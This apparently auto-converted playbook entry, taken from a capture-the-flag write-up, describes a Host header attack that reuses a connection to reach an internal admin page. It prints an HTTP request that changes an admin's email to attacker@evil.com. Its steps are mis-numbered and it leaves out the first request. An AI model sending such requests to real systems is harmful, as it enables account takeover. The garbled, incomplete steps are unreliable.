---
id: challenge-host-header-attack-13e263
name: host header attack
description: If the web server validates only the first request, we may be able to exploit the second request by keeping the connection and changing the Host header to the internal page.
category: pwn
triggers: [host header attack, general, unknown, host, header, attack]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-b266113a95da
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# host header attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-b266113a95da.json` (`TECH-02D011E0F1213DC3`)
**Source validation:** `imported`

## When to use

- host header attack
- general
- Unknown

## Steps

### 1. 2. Send the Second Request.

As a result, we may be able to change the admin's email to arbitrary email.

```bash
POST /admin/change-email HTTP/2
Host: {target_ip}

email=admin@example.com&new_email_1=attacker@evil.com&new_email_2=attacker@evil.com
```

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
